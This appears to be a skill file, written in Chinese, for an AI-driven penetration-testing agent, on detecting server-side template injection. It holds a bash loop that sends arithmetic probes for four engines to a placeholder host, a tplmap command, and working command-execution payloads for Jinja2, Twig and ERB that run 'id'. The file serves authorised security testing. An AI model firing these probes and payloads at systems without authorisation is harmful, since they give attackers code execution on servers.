---
name: ssti
description: "服务端模板注入 SSTI 检测"
---

# 模板注入 (SSTI) 检测

- **先发数学四连探针判引擎**：`{{7*7}}` / `${7*7}` / `#{7*7}` / `<%= 7*7 %>`，看哪个算出 `49`；原样回显 `{{7*7}}` 说明未渲染。
- **按引擎选对应载荷，严禁跨引擎盲打**：Jinja2 (`{{7*7}}`)/Twig/Freemarker/ERB 语法互不通用；沙箱失败 2 次即转其他入口。

```bash
for p in '{{7*7}}' '${7*7}' '#{7*7}' '<%= 7*7 %>'; do
  echo "== $p"; curl -s -m 8 -G "http://<HOST>:<PORT>/" --data-urlencode "<PARAM>=$p" | head -c 250; echo
done
# 命中可用 tplmap 定向验证：tplmap -u "http://<HOST>:<PORT>/?<PARAM>=*" --level 3
# 常见只读命令回显参考：
# Jinja2: {{ cycler.__init__.__globals__.os.popen('id').read() }}
# Twig  : {{ ['id']|filter('system') }}
# ERB   : <%= `id` %>
```
- **判据**：数学表达式返回计算值 `49` 且后续只读命令返回 `uid=`。

